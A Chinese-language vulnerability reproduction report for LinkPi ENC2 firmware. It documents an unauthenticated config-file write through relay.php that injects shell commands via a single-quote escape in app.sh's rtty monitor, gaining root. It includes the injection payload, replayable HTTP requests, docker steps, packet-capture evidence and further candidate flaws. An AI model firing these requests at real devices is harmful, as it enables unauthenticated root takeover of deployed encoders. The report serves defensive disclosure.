# VULN-appsh-rtty-config-cmd-injection —— LinkPi ENC2 20260930 `/link/shell/app.sh` 服务监管脚本命令注入（未认证写 `/link/config/rtty.json` → `mk_rtty_monitor` 单引号逃逸 → `sh -c`，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`）
- 发现来源：本轮自审（`/link/shell/` 全部脚本 + 未认证配置写路径）
- 漏洞组件：`/link/shell/app.sh` 的 `start_monitor()` → `mk_rtty_monitor()`（124–153 行）
  + `start_monitor()` 274 行 `sh -c "$prog" &`
- 根因：
  1. `/link/webflex/link/relay.php`（未认证派发器，CVE-2026-155911 同源）可调用
     `Link\Ctx\Conf::saveConfigFile()` → `file_put_contents("/link/" . $path, $data)`，
     未认证写入任意路径。攻击者写 `/link/config/rtty.json`：
     `{"enable":true,"ip":"...","id":"<payload>","des":"d","token":""}`。
  2. `/link/shell/init.sh` 第 20 行在每次启动时执行 `/link/shell/app.sh start &`；
     `app.sh` 的 `start_monitor()` 每 3 秒遍历 `/tmp/app.monitor.list`。`/usr/bin/rtty`
     在列表中；rtty 默认不运行（`rtty.json` 的 `enable` 默认 false），于是每轮循环都会：

         app_path=/usr/bin/rtty -> prog=$(mk_rtty_monitor)

     `mk_rtty_monitor()` 读 `/link/config/rtty.json` 后拼出（app.sh 124–153）：

         rttypath="/usr/bin/rtty -I '$id' -h '$ip' -p 5912 -a -v -d '$des'"

     `id`/`ip`/`des`/`token` 被直接塞进单引号字符串，**没有转义单引号**。
     `start_monitor()` 用 `sh -c "$prog" &` 重新解析该字符串，于是 `id` 里的 `'`
     可以逃出单引号：

         id = x' & id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; #

     `sh -c` 实际执行：

         /usr/bin/rtty -I 'x' & id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; #' -h '127.0.0.1' ...

     `#` 之后的 `-h ...` 等被注释掉；注入命令以 root 执行（app.sh 由 init 以 root 启动，
     php-fpm 也是 root）。
- 触发（全部经 nginx 80 端口、未认证）：
  1. `POST /link/relay.php`，body
     `{"url":"conf/saveConfigFile","data":{"path":"config/rtty.json","data":"<上面的 JSON 字符串>"}}`
  - 下一次 `start_monitor` 循环（≤3 秒）即执行注入。
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`（Web UI 有 `session.php` 会话门）
  - 对照 2：触发前 `GET /config/rtty_<hex>.txt` → **404**
  - 触发：`POST /link/relay.php` → 200 `{"result": "OK"}`
  - 读回：`GET /config/rtty_<hex>.txt` → **200**，内容 `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
  - 来源：同一条注入命令写出的 `/proc/net/tcp` 快照中，`:80` 有来自 `192.168.65.1` 的
    ESTABLISHED 连接（非回环的 Docker 端口转发客户端）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302 `/login.php`
- 证据：`evidence/VULN-appsh-rtty-config-cmd-injection.pcap`（见 §5）、
  `poc/VULN-appsh-rtty-config-cmd-injection.py`、本报告
- 估计严重度：CWE-78（OS 命令注入）→ root RCE，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界

- 需要的运行状态：
  - **`/link/shell/app.sh start` 的 `start_monitor()` 循环在运行**。真实固件
    `/link/shell/init.sh` 第 20 行无条件执行 `/link/shell/app.sh start &`，即出厂设备默认运行。
  - 本实验镜像（`entry.sh` 只启动 php-fpm 与 nginx）没有自动拉起它，因此**在实验容器内按固件
    启动方式手工启动**（不改镜像、不加特权、不发布新端口）：
    ```bash
    docker exec -d linkpi_enc2_20260930 sh -c \
      '. /etc/profile; cd /link/shell; sh /link/shell/app.sh start > /tmp/app.log 2>&1'
    ```
  - `/usr/bin/rtty` 在固件 rootfs 中存在（55 KB，默认 enable=false，故不会自己运行）。
- 容器内实测要点（如实记录）：
  - 容器 PID 1 是 `busybox tail -f /dev/null`，不回收僵尸进程。第一次注入后
    `/usr/bin/rtty` 进程退出并留下 `[rtty]` 僵尸，`ps -eo comm` 仍返回 `rtty`，
    `procExists rtty` 为真，`start_monitor` 之后不再重入 `mk_rtty_monitor` 分支
    （真机 init 会回收僵尸，则每次 rtty 退出后循环都会重试）。
    因此**每次复现需要一个全新容器**。
  - 本轮复现前按 init.sh 顺序先起 `NetManager` 再起 `app.sh start`（见 §4）；随后等
    `onvif_srvd`/`wsdd` 启动稳定后运行 PoC。
  - 未测：真实设备重启后的行为、rtty 正常启用（enable=true 且合法 id）时的行为。
- 与已交付条目的关系：
  - `/link/relay.php` 的未认证任意写已作为 `VULN-relay-saveconfigfile-filewrite-rce`
    交付（可写 webshell 得 root RCE）。本条是**另一个独立根因**：`/link/shell/app.sh`
    拼接配置值时的单引号逃逸（修 relay.php 鉴权可断开该链；只改 relay sink 或
    只修 webshell 写法，本条仍成立）。
  - 同一根因（app.sh 配置值拼接进 `sh -c`）的另一个输入是 `/RPC2 net.update` 的 `gw`，
    见 `REPORT-VULN-appsh-onvif-gw-cmd-injection.md`（同一文件、不同函数与输入）。

## 3. 复现环境

- 固件/镜像（ENC2 20260930）：
  - 固件 zip sha256 `cf6a085a4e20d24c71d0e7503679e89387117c6ca2ec0040d9f825809aae9f59`；
    `rootfs.img` sha256 `b4e64cde528e01891c0be4c4f639727f4610abb23de42ae279295dc585e8e146`
  - 镜像 `linkpi-enc2:20260930`，digest
    `sha256:7a46fd63a3ae2a8774f7387ef156aa8310e6b8ccec33344009f08ef67eb855be`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57234）；nginx/1.22.1、PHP/8.0.28
- 本轮改动：**仅实验容器内**启动 vendor `NetManager` 与 `app.sh start`（见 §4），镜像未改；
  PoC 写入 `/link/config/rtty.json`（漏洞自身效果）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2_20260930 linkpi-enc2:20260930
PORT=$(docker port linkpi_enc2_20260930 80/tcp | sed 's/.*://')
# 按固件 init.sh 的顺序启动 NetManager，再启动 app.sh start（entry.sh 不启动它们）
docker exec -d linkpi_enc2_20260930 sh -c '. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
docker exec -d linkpi_enc2_20260930 sh -c '. /etc/profile; cd /link/shell; sh /link/shell/app.sh start > /tmp/app.log 2>&1'
# 等 start_monitor 第一轮跑完（onvif_srvd / wsdd 起来）
docker exec linkpi_enc2_20260930 sh -c \
  'i=0; while [ $i -lt 200 ]; do ps -eo comm | grep -q onvif_srvd && break; usleep 100000; i=$((i+1)); done'
bash $KIT/scripts/repro-verify.sh poc/VULN-appsh-rtty-config-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-appsh-rtty-config-cmd-injection \
    --capture-port "$PORT" --iface lo0 --project . --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<probe>`/`<src>` 名；除 §5 注明的 keep-alive 连接外，
每个请求都带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | 打开一条 `Connection: keep-alive` 的 `GET /dashboard.php` 并保持（用于来源证据） | 302 |
| 2 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 3 | `GET /config/rtty_<hex>.txt` | 404（对照） |
| 4 | `POST /link/relay.php`（`conf/saveConfigFile` 写 `config/rtty.json`） | 200 `{"result":"OK"}` |
| 5 | 轮询 `GET /config/rtty_<hex>.txt`（每 0.3s，≤25s） | 约 3s 后 200，`uid=0(root) gid=0(root) groups=0(root),1001(audio)` |
| 6 | `GET /config/rtty_src_<hex>.txt` | 200，`/proc/net/tcp` 中 `172.17.0.21:80 <- 192.168.65.1:<port>` ESTABLISHED |
| 7 | `GET /dashboard.php` | 仍 302（web 层不受影响） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c90dca43ddc8f64c2cab6652
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=2194814da40fa44a2759805a00466701; path=/
Location: /login.php
```

### 第 2 步：触发：未认证 `POST /link/relay.php` → `conf/saveConfigFile` 写 `config/rtty.json`，`id` 字段注入

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 267
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-c90dca43ddc8f64c2cab6652
Connection: close

{"url": "conf/saveConfigFile", "data": {"path": "config/rtty.json", "data": "{\"enable\": true, \"ip\": \"127.0.0.1\", \"id\": \"x' & id > /link/config/rtty_d4c53d3c.txt; cat /proc/net/tcp > /link/config/rtty_src_a646b9f6.txt; #\", \"des\": \"d\", \"token\": \"\"}"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{
    "result": "OK"
}
```

### 第 3 步：读回：`GET /config/rtty_<hex>.txt` → `uid=0(root)`（app.sh `mk_rtty_monitor` 取 `id` 拼进 shell）

```http
GET /config/rtty_d4c53d3c.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c90dca43ddc8f64c2cab6652
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 4 步：来源：`GET /config/rtty_src_<hex>.txt`

```http
GET /config/rtty_src_a646b9f6.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-c90dca43ddc8f64c2cab6652
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  17: 150011AC:0050 0141A8C0:8889 01 00000000:00000000 00:00000000 00000000     0        0 453035889 1 00000000d2b372ff 20 4 31 10 -1
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-appsh-rtty-config-cmd-injection.pcap`：**206 帧**；sha256 `1f22004ed2abc61f7d43e4fbcc1e3e5b11db2d3b107f2f6e5a6f1edf7fc272bd`
- nonce：`RV-c90dca43ddc8f64c2cab6652`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 头 **16** 处，等于本次 PoC 给出的带 nonce 请求数，证明抓包来自本次运行）
- 抓包：iface `lo0`，filter `tcp port 57234`（宿主发布端口）
- 逐帧（`tshark` 复核；17 个 HTTP 请求、17 条 TCP 会话、共 206 帧）：
  - 帧 5 `GET /dashboard.php` → 帧 7（`302`）
  - 帧 13 `GET /dashboard.php` → 帧 15（`302`）
  - 帧 25 `GET /config/rtty_d4c53d3c.txt` → 帧 27（`404`）
  - 帧 39 `POST /link/relay.php` → 帧 41（`200`）
  - 帧 51 `GET /config/rtty_d4c53d3c.txt` → 帧 53（`404`）
  - 帧 63 `GET /config/rtty_d4c53d3c.txt` → 帧 65（`404`）
  - 帧 75 `GET /config/rtty_d4c53d3c.txt` → 帧 77（`404`）
  - 帧 87 `GET /config/rtty_d4c53d3c.txt` → 帧 89（`404`）
  - 帧 99 `GET /config/rtty_d4c53d3c.txt` → 帧 101（`404`）
  - 帧 111 `GET /config/rtty_d4c53d3c.txt` → 帧 113（`404`）
  - 帧 123 `GET /config/rtty_d4c53d3c.txt` → 帧 125（`404`）
  - 帧 135 `GET /config/rtty_d4c53d3c.txt` → 帧 137（`404`）
  - 帧 147 `GET /config/rtty_d4c53d3c.txt` → 帧 149（`404`）
  - 帧 159 `GET /config/rtty_d4c53d3c.txt` → 帧 161（`404`）
  - 帧 171 `GET /config/rtty_d4c53d3c.txt` → 帧 173（`200`）
  - 帧 183 `GET /config/rtty_src_a646b9f6.txt` → 帧 185（`200`）
  - 帧 199 `GET /dashboard.php` → 帧 201（`302`）

### 5.2 关键响应 / 日志

- `POST /link/relay.php` 响应：`{"result": "OK"}`
- 读回：`GET /config/rtty_d4c53d3c.txt` → `uid=0(root) gid=0(root) groups=0(root),1001(audio)`
- 来源：`GET /config/rtty_src_a646b9f6.txt` → ESTABLISHED
  `172.17.0.21:80 <- 192.168.65.1:<port>`
- 容器内 `ps`：`[rtty]` 僵尸（注入后 `/usr/bin/rtty -I x` 立即退出）
- 容器内 `/link/config/rtty.json` 被写入 PoC 的 JSON（见 §4 第 4 步）

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /config/<probe>.txt` | 404 | 404 |
| 触发 | `POST /link/relay.php` 写 `config/rtty.json` | 200 OK | 200 |
| 验证 | ≤3s 后 `GET /config/<probe>.txt` | 200 含 `uid=0(root)` | 200 命中 |
| 来源 | 同一条注入命令写 `/proc/net/tcp` | 非回环 ESTABLISHED :80 | `192.168.65.1` |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 本轮其他已测候选（未出条目，如实记录）

> 说明：本节候选来自 ENC1 20260930 同源代码面的上一轮审计记录；ENC2 本轮未对该节各项逐条重测，本节不作为本条结论的依据。

- **`/link/shell/app.sh` 其它 `mk_*` 函数的配置拼接**：
  - `mk_onvif_srvd` 的 `--ifs $eth` / `mk_onvif_wsdd` 的 `--if_name $eth`（`eth` 来自
    `/RPC2 net.getState` 的 `gw`）——同根因另一输入，已单独立条
    `VULN-appsh-onvif-gw-cmd-injection`。
  - `mk_onvif_srvd` 的 `$srvdname`（`/link/config/config.json` 的 `stream.suffix` 等未引用
    拼进 `sh -c`）——与上条同一函数、同根因，未单独立条。
  - `mk_tailscaled_monitor` / `mk_frp_monitor` / `mk_led_monitor` 等命令为常量字符串，
    无可注入值。
- **`/link/shell/` 其余脚本**：
  - `ndi.sh`：`ip addr show dev $eth` —— `$eth` 来自 net.getState，但**变量展开不会重新
    解析 shell 元字符**（命令里没有 `eval`/`sh -c`），不构成注入。
  - `ntp.sh`（`ntpdate -u $(jget server)`）、`cron.sh`（`ntpd -p $server`）、`mount.sh`、
    `fusb.sh` 等：同样是无 `eval`/`sh -c` 的变量展开，不构成注入。
  - `gpio.sh`：`eval "\`jget gpio.mux\` > /dev/null"`、`eval "\`jget gpio.dir\`"` 读
    `/link/config/hardware.json` 的 `gpio.mux`/`gpio.dir` —— 若攻击者经 relay.php 写
    `hardware.json` 把 `gpio.mux` 设为命令，则下次 `gpio.sh`（init.sh 第 19 行每次启动
    `/link/shell/gpio.sh &`）运行到 `eval` 时执行 → root 命令注入候选。**本轮未实测**
    （容器内 `gpio.sh` 依赖 himm 寄存器，未启动）。
  - `update.sh`：启动时 `fw_setenv -s /link/config/uboot_env.txt`（若可写该文件可改 uboot
    环境）。**未实测**（容器无 uboot 环境），列为候选。
  - `tailscale.sh`：`/usr/bin/tailscale $1`，`$1` 由 `ctx/system.php` 的 `tailscale` 方法
    拼 `exec("/link/shell/tailscale.sh ".$param["cmd"])` — 已是 relay 命令注入类，未单列。
- **PTZ（/RPC5 7010）SSRF 外联实证**：本轮未做（容器内 PTZ 初始化后 qemu 崩溃；
  未布置监听端），仍为候选。
- **mqtt（6004）SIGSEGV 根因**：本轮未继续分析，仍为候选。
- **其它 daemon 的 NULL-deref（jsonrpc）**：同根因，只记录不重复出条目。
- **未启动服务** `/socket.io`、`/logger.io`、`/webrtc`、rtmp 1935/8888/8801/8802/88：
  容器内未起，未测。

## 8. 参考

- 固件 `/link/shell/app.sh`（`mk_rtty_monitor` 124–153 行、`start_monitor` 236–277 行、
  274 行 `sh -c "$prog" &`）；`/link/shell/init.sh` 第 20 行；
  `/link/webflex/link/ctx/conf.php` `saveConfigFile`（`file_put_contents("/link/".$path,...)`）；
  `/link/webflex/link/relay.php`
- `/usr/nginx/conf/web.conf`（`location /config/ { alias /link/config/; }`，未认证读回）
- `REPORT-CVE-2026-155911.md`（镜像/固件环境）、
  `REPORT-VULN-relay-saveconfigfile-filewrite-rce.md`（relay.php 任意写）、
  `REPORT-VULN-appsh-onvif-gw-cmd-injection.md`（app.sh 同根因另一输入）
